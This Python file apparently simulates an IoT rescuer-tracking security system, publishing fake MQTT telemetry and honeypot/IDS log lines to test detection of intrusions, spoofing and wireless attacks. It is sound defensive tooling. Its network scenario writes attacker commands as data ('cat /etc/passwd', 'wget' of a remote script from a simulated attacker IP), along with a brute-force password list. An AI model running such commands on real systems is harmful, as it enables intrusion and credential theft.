#!/usr/bin/env python3
"""Hardware-free simulator. Publishes the same MQTT messages the ESP32 firmware does and
writes the same log lines Cowrie / Suricata / Mosquitto write, so the backend cannot tell
the difference. When the real boards arrive, stop this script and nothing else changes.

    python tools/simulate.py                          # two rescuers walking, CSI presence
    python tools/simulate.py --scenario demo          # scripted story of every alert, loops
    python tools/simulate.py --scenario intruder      # untagged person in Room B
    python tools/simulate.py --scenario geofence      # T2 walks into the danger zone
    python tools/simulate.py --scenario sos           # SOS + man-down from tags
    python tools/simulate.py --scenario spoof         # forged + replayed tag messages
    python tools/simulate.py --scenario network       # port scan, SSH brute force, honeytoken, decoy, MQTT abuse
    python tools/simulate.py --scenario wireless      # deauth flood + evil-twin AP

Most people run it through `make demo` (tools/demo.py), which also starts a broker and the backend.

What is simulated, and how it maps to real hardware:
  * Anchors + tags (active): every tag publishes RSSI from each anchor using the log-distance
    path-loss model in config/site.yaml, plus Gaussian noise and random dropouts.
  * CSI nodes (passive): each node reports "moving" when any person, tagged or not, is in its zone.
  * Decoys and the WIDS sniffer publish their MQTT events.
  * Cowrie, Suricata and Mosquitto are replaced by appending lines to the log files the backend
    tails (COWRIE_LOG, SURICATA_LOG, MOSQUITTO_LOG).
  * Ground truth goes to secureedge/sim/world/truth so the dashboard can show localization error.
    Real hardware never publishes it.

Signing keys come from TAG_KEYS ("T1:key1,T2:key2"), same as the backend.
"""
from __future__ import annotations

import argparse
import hashlib
import hmac
import json
import math
import os
import random
import time
from collections.abc import Callable
from dataclasses import dataclass, field
from datetime import UTC, datetime
from pathlib import Path

import yaml

ROOT = Path(__file__).resolve().parents[1]
XY = tuple[float, float]
PathFn = Callable[[float], "XY | None"]
Event = tuple[float, str, Callable[["Ctx"], None]]

SCENARIOS = ["walk", "intruder", "geofence", "sos", "spoof", "network", "wireless", "demo"]
DEMO_CYCLE_S = 170.0     # one full story; long enough for the 30 s alert de-duplication to reset


# ---------------------------------------------------------------- helpers ---------
def keys() -> dict[str, str]:
    out = {}
    for pair in filter(None, os.getenv("TAG_KEYS", "").split(",")):
        t, _, k = pair.partition(":")
        out[t.strip()] = k.strip()
    return out


def sign(key: str, tag: str, seq: int, readings: list[dict]) -> str:
    body = ",".join(f"{r['a']}:{int(r['r'])}" for r in readings)
    return hmac.new(key.encode(), f"{tag}|{seq}|{body}".encode(), hashlib.sha256).hexdigest()


def rssi(d: float, tx: float, n: float, noise: float) -> float:
    return tx - 10 * n * math.log10(max(d, 0.3)) + random.gauss(0, noise)


def in_rect(p: XY, rect: list[float]) -> bool:
    return rect[0] <= p[0] < rect[2] and rect[1] <= p[1] < rect[3]


def polyline(points: list[XY], speed: float, loop: bool = True) -> PathFn:
    """Walk through points at `speed` m/s. loop=True closes the path and repeats it;
    otherwise the walker stops at the last point."""
    pts = points + [points[0]] if loop else points
    legs = list(zip(pts, pts[1:], strict=False))
    lengths = [math.dist(a, b) for a, b in legs]
    total = sum(lengths)

    def at(t: float) -> XY:
        d = t * speed
        d = d % total if loop else min(d, total)
        for (a, b), seg in zip(legs, lengths, strict=True):
            if d <= seg:
                f = d / seg if seg else 0.0
                return a[0] + (b[0] - a[0]) * f, a[1] + (b[1] - a[1]) * f
            d -= seg
        return pts[-1]
    return at


def schedule(*legs: tuple[float, float | None, PathFn | None]) -> PathFn:
    """[(start_s, end_s or None, path), ...]: the first leg active at time t wins.
    Each path gets time relative to its own start. Outside every leg = not on site."""
    def at(t: float) -> XY | None:
        for start, end, fn in legs:
            if t >= start and (end is None or t < end):
                return fn(t - start) if fn else None
        return None
    return at


@dataclass
class Person:
    id: str
    path: PathFn
    tag: str | None = None          # None = not wearing a tag (visitor or intruder)


# ---------------------------------------------------------------- world -----------
@dataclass
class World:
    site: dict
    scenario: str = "walk"
    noise_db: float = 2.5
    dropout: float = 0.05           # chance an anchor reading is missing from a tag message
    people: list[Person] = field(default_factory=list)

    def __post_init__(self):
        if not self.people:
            self.people = build_people(self.site, self.scenario)

    def positions(self, t: float) -> dict[str, tuple[XY, Person]]:
        out = {}
        for p in self.people:
            xy = p.path(t)
            if xy is not None:
                out[p.id] = (xy, p)
        return out

    def tag_readings(self, xy: XY) -> list[dict]:
        loc = self.site["localization"]
        out = []
        for a, pos in self.site["anchors"].items():
            if random.random() < self.dropout:
                continue
            d = math.dist(xy, (pos["x"], pos["y"]))
            out.append({"a": a, "r": round(rssi(d, loc["tx_power_1m"], loc["path_loss_n"], self.noise_db))})
        return out

    def presence(self, t: float) -> dict[str, dict]:
        """CSI node id -> presence message, from who is physically in that node's zone."""
        pos = self.positions(t)
        out = {}
        for node, cfg in self.site.get("csi_nodes", {}).items():
            zone = cfg["zone"]
            rect = self.site["zones"][zone]["rect"]
            moving = any(in_rect(xy, rect) for xy, _ in pos.values())
            score = random.uniform(0.55, 0.95) if moving else random.uniform(0.01, 0.08)
            out[node] = {"zone": zone, "state": "moving" if moving else "empty",
                         "score": round(score, 3), "frames": random.randint(40, 55)}
        return out


def build_people(site: dict, scenario: str) -> list[Person]:
    """Who is in the building and where they walk. Coordinates suit the default
    12 x 8 m site in config/site.yaml; edit the waypoints if you change the floor plan."""
    tags = list(site["tags"])
    t1 = tags[0]
    t2 = tags[1] if len(tags) > 1 else None
    demo = scenario == "demo"

    # Rescuer 1 patrols Room A.
    patrol_a = polyline([(1.5, 1.5), (4.5, 1.5), (4.5, 6.5), (1.5, 6.5)], speed=0.7)
    people = [Person(t1, patrol_a, tag=t1)]

    if t2:
        # Rescuer 2 loops through Room A and the corridor.
        loop_b = polyline([(2.0, 4.0), (5.0, 2.0), (7.0, 2.0), (7.0, 6.0), (5.0, 6.0)], speed=0.8)
        into_danger = polyline([(5.0, 6.0), (7.0, 5.0), (8.5, 5.5), (10.5, 6.5)], speed=0.8, loop=False)
        back_out = polyline([(10.5, 6.5), (8.5, 5.5), (7.0, 5.0), (5.0, 6.0)], speed=0.8, loop=False)
        if scenario == "geofence":
            path = schedule((8, 23, into_danger), (23, 33, back_out), (0, None, loop_b))
        elif demo:   # danger-zone excursion at 60-85 s of each cycle
            path = schedule((60, 75, into_danger), (75, 85, back_out), (0, None, loop_b))
        else:
            path = loop_b
        people.append(Person(t2, path, tag=t2))

    # Untagged intruder slips into Room B through the corridor door.
    sneak = polyline([(8.4, 1.0), (10.5, 1.5), (11.0, 3.5), (9.5, 3.0)], speed=0.6)
    if scenario == "intruder":
        people.append(Person("intruder", schedule((8, None, sneak))))
    elif demo:       # in Room B at 20-48 s of each cycle
        people.append(Person("intruder", schedule((20, 48, sneak))))
    return people


# ---------------------------------------------------------------- attacks ---------
SCANNER, BRUTER, INSIDER = "10.42.0.66", "10.42.0.77", "10.42.0.91"
WORDLIST = ["123456", "password", "admin", "root", "toor", "raspberry", "12345678", "qwerty", "admin123", "esp32"]


class LogWriter:
    """Appends lines in the formats backend/app/security/logs.py parses."""

    def __init__(self):
        data = ROOT / "data" / "logs"
        self.cowrie = Path(os.getenv("COWRIE_LOG") or data / "cowrie" / "cowrie.json")
        self.suricata = Path(os.getenv("SURICATA_LOG") or data / "suricata" / "eve.json")
        self.mosquitto = Path(os.getenv("MOSQUITTO_LOG") or data / "mosquitto" / "mosquitto.log")

    @staticmethod
    def _append(path: Path, line: str) -> None:
        path.parent.mkdir(parents=True, exist_ok=True)
        with open(path, "a") as f:
            f.write(line + "\n")

    @staticmethod
    def _ts() -> str:
        return datetime.now(UTC).isoformat(timespec="microseconds").replace("+00:00", "Z")

    def cowrie_event(self, eventid: str, ip: str, **kw) -> None:
        self._append(self.cowrie, json.dumps({"eventid": eventid, "src_ip": ip, "dst_port": 22,
                                              "protocol": "ssh", "timestamp": self._ts(), **kw}))

    def suricata_alert(self, ip: str, port: int, sig: str, sid: int, severity: int) -> None:
        self._append(self.suricata, json.dumps({
            "timestamp": self._ts(), "event_type": "alert", "src_ip": ip, "src_port": random.randint(40000, 60000),
            "dest_ip": "10.42.0.1", "dest_port": port, "proto": "TCP",
            "alert": {"action": "allowed", "signature_id": sid, "signature": sig, "severity": severity}}))

    def mosquitto_denied(self, ip: str, client: str) -> None:
        self._append(self.mosquitto, f"{int(time.time())}: Client {client} from {ip} disconnected, not authorised.")


def network_timeline(t0: float) -> list[Event]:
    """Port scan + decoy recon (suspicious), SSH brute force (high), honeytoken login (high), MQTT abuse."""
    def scan(c: Ctx) -> None:
        for port in random.sample([21, 22, 23, 80, 443, 1883, 8080, 8883], 6):
            c.logs.suricata_alert(SCANNER, port, "SE SYN scan burst", 9000001, 2)

    def decoy_recon(c: Ctx) -> None:
        c.pub("secureedge/decoy/D1/access", {"service": "http", "src": SCANNER, "port": 80, "path": "/config"})

    def brute_step(i: int) -> Callable[[Ctx], None]:
        def f(c: Ctx) -> None:
            if i == 0:
                c.logs.cowrie_event("cowrie.session.connect", BRUTER)
            c.logs.cowrie_event("cowrie.login.failed", BRUTER, username="root", password=WORDLIST[i % len(WORDLIST)])
            if i == 7:
                c.logs.suricata_alert(BRUTER, 22, "SE SSH brute force", 9000002, 1)
        return f

    def honeytoken(c: Ctx) -> None:
        c.logs.cowrie_event("cowrie.session.connect", INSIDER)
        c.logs.cowrie_event("cowrie.login.success", INSIDER, username="svc_backup", password="Gr33nV4lve!")
        for cmd in ["uname -a", "cat /etc/passwd", "wget http://10.42.0.91/x.sh"]:
            c.logs.cowrie_event("cowrie.command.input", INSIDER, input=cmd)

    def mqtt_abuse(c: Ctx) -> None:
        for i in range(3):
            c.logs.mosquitto_denied(INSIDER, f"T1-clone-{i}")

    ev: list[Event] = [(t0, f"port scan from {SCANNER}", scan),
                       (t0 + 3, "decoy D1 /config fetched", decoy_recon)]
    ev += [(t0 + 8 + i * 0.8, f"SSH brute force from {BRUTER}" if i == 0 else "", brute_step(i)) for i in range(10)]
    ev += [(t0 + 20, f"honeytoken login on honeypot from {INSIDER}", honeytoken),
           (t0 + 25, f"MQTT ACL violations from {INSIDER}", mqtt_abuse)]
    return ev


def wireless_timeline(t0: float) -> list[Event]:
    def deauth(c: Ctx) -> None:
        c.pub("secureedge/wids/W1/event", {"type": "deauth_flood", "count": random.randint(40, 90), "window_s": 10})

    def rogue(c: Ctx) -> None:
        c.pub("secureedge/wids/W1/event", {"type": "rogue_ap", "ssid": "SecureEdge-IoT",
                                           "bssid": "de:ad:be:ef:13:37", "channel": 6, "rssi": -41})
    return [(t0, "deauth flood", deauth), (t0 + 4, "evil-twin AP", rogue)]


def spoof_timeline(t0: float, tag: str) -> list[Event]:
    forged = [{"a": "A5", "r": -40}, {"a": "A6", "r": -45}, {"a": "A2", "r": -80}]

    def forge(c: Ctx) -> None:   # bad signature; only rejected when TAG_KEYS is set
        c.pub(f"secureedge/tag/{tag}/rssi", {"seq": c.seq[tag] + 1, "readings": forged, "sig": "0" * 64})

    def replay(c: Ctx) -> None:  # stale sequence number
        c.pub(f"secureedge/tag/{tag}/rssi", {"seq": 1, "readings": forged})
    return [(t0, f"forged telemetry for {tag}", forge), (t0 + 2, f"replayed telemetry for {tag}", replay)]


def tag_events_timeline(t0: float, t1: str, t2: str | None) -> list[Event]:
    ev: list[Event] = [(t0, f"SOS button on {t1}", lambda c: c.pub(f"secureedge/tag/{t1}/event", {"type": "sos"}))]
    if t2:
        ev.append((t0 + 5, f"man-down from {t2}", lambda c: c.pub(f"secureedge/tag/{t2}/event", {"type": "mandown"})))
    return ev


def _note(label: str) -> Callable[[Ctx], None]:
    return lambda c: None


def timeline(scenario: str, site: dict) -> list[Event]:
    tags = list(site["tags"])
    t1, t2 = tags[0], (tags[1] if len(tags) > 1 else None)
    match scenario:
        case "network":
            return network_timeline(5)
        case "wireless":
            return wireless_timeline(5)
        case "spoof":
            return spoof_timeline(5, t1) + spoof_timeline(40, t1)
        case "sos":
            return tag_events_timeline(5, t1, t2)
        case "intruder":
            return [(8, "intruder enters Room B (no tag)", _note(""))]
        case "geofence":
            return [(8, f"{t2} heads into the danger zone", _note(""))] if t2 else []
        case "demo":
            # 0-20 normal | 20-48 intruder | 60-85 geofence | 90 network | 125 wireless
            # 135 spoof | 145 SOS + man-down | quiet until 170, then the story repeats
            return [(0, "normal operation: rescuers walking", _note("")),
                    (20, "intruder enters Room B (no tag)", _note("")),
                    (60, f"{t2} heads into the danger zone", _note(""))] + \
                network_timeline(90) + wireless_timeline(125) + spoof_timeline(135, t1) + \
                tag_events_timeline(145, t1, t2)
    return []


# ---------------------------------------------------------------- runtime ---------
class Ctx:
    def __init__(self, client, logs: LogWriter, seq: dict[str, int]):
        self.client, self.logs, self.seq = client, logs, seq

    def pub(self, topic: str, msg: dict) -> None:
        self.client.publish(topic, json.dumps(msg), qos=0)


def heartbeat_devices(site: dict) -> list[tuple[str, str]]:
    return ([("anchor", a) for a in site["anchors"]] + [("tag", g) for g in site["tags"]] +
            [("csi", n) for n in site.get("csi_nodes", {})] + [("decoy", d) for d in site.get("decoys", {})] +
            [("wids", "W1")])


def main() -> None:
    import paho.mqtt.client as mqtt

    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--host", default=os.getenv("MQTT_HOST", "localhost"))
    ap.add_argument("--port", type=int, default=int(os.getenv("MQTT_PORT", "1883")))
    ap.add_argument("--user", default=os.getenv("SIM_USER"))
    ap.add_argument("--password", default=os.getenv("SIM_PASSWORD"))
    ap.add_argument("--scenario", choices=SCENARIOS, default="walk")
    ap.add_argument("--rate", type=float, default=2.0, help="tag updates per second")
    ap.add_argument("--noise", type=float, default=2.5, help="RSSI noise, dB standard deviation")
    ap.add_argument("--duration", type=float, default=0, help="seconds, 0 = forever")
    ap.add_argument("--once", action="store_true", help="demo: play the story once instead of looping")
    ap.add_argument("--seed", type=int, default=None, help="repeatable noise for experiments")
    args = ap.parse_args()
    random.seed(args.seed)

    site = yaml.safe_load(open(os.getenv("SITE_FILE") or ROOT / "config" / "site.yaml"))
    world = World(site, args.scenario, noise_db=args.noise)
    k = keys()

    c = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2, client_id=f"sim-{random.randint(0, 9999)}")
    if args.user:
        c.username_pw_set(args.user, args.password)
    for attempt in range(20):
        try:
            c.connect(args.host, args.port)
            break
        except OSError:
            if attempt == 19:
                raise SystemExit(f"No MQTT broker at {args.host}:{args.port}. Use `make demo` (built-in broker) "
                                 "or start one with `make broker` (Docker).") from None
            time.sleep(0.5)
    c.loop_start()

    seq = {t: 0 for t in site["tags"]}
    ctx = Ctx(c, LogWriter(), seq)
    events = sorted(timeline(args.scenario, site), key=lambda e: e[0])
    cycle = DEMO_CYCLE_S if args.scenario == "demo" and not args.once else None
    print(f"simulator: scenario={args.scenario} broker={args.host}:{args.port} "
          f"signed={'yes' if k else 'no'} people={[p.id for p in world.people]}", flush=True)

    t0 = time.time()
    fired: set[tuple[int, int]] = set()
    first, last_status = True, -10.0
    while not args.duration or time.time() - t0 < args.duration:
        t = time.time() - t0
        n_cycle, tc = (int(t // cycle), t % cycle) if cycle else (0, t)

        # Active localization: each tag publishes the RSSI it hears from the anchors.
        positions = world.positions(tc)
        for xy, person in positions.values():
            if not person.tag:
                continue
            tag = person.tag
            readings = world.tag_readings(xy)
            seq[tag] += 1
            msg = {"seq": seq[tag], "readings": readings, "boot": first}
            if tag in k:
                msg["sig"] = sign(k[tag], tag, seq[tag], readings)
            ctx.pub(f"secureedge/tag/{tag}/rssi", msg)
        first = False

        # Passive sensing: CSI presence per zone.
        for node, msg in world.presence(tc).items():
            ctx.pub(f"secureedge/csi/{node}/presence", msg)

        # Ground truth for the dashboard's error readout (simulation only).
        ctx.pub("secureedge/sim/world/truth", {"people": [
            {"id": pid, "x": round(xy[0], 2), "y": round(xy[1], 2), "tag": p.tag}
            for pid, (xy, p) in positions.items()]})

        # Scripted events.
        for i, (at, label, action) in enumerate(events):
            if tc >= at and (n_cycle, i) not in fired:
                fired.add((n_cycle, i))
                action(ctx)
                if label:
                    print(f"[{t:6.1f}s] {label}", flush=True)

        # Heartbeats from every configured device.
        if t - last_status >= 10:
            last_status = t
            for i, (kind, dev) in enumerate(heartbeat_devices(site)):
                ctx.pub(f"secureedge/{kind}/{dev}/status", {"online": True, "ip": f"10.42.0.{20 + i}",
                                                           "rssi": random.randint(-65, -40), "uptime": int(t)})
        time.sleep(1 / args.rate)
    c.loop_stop()
    c.disconnect()


if __name__ == "__main__":
    main()
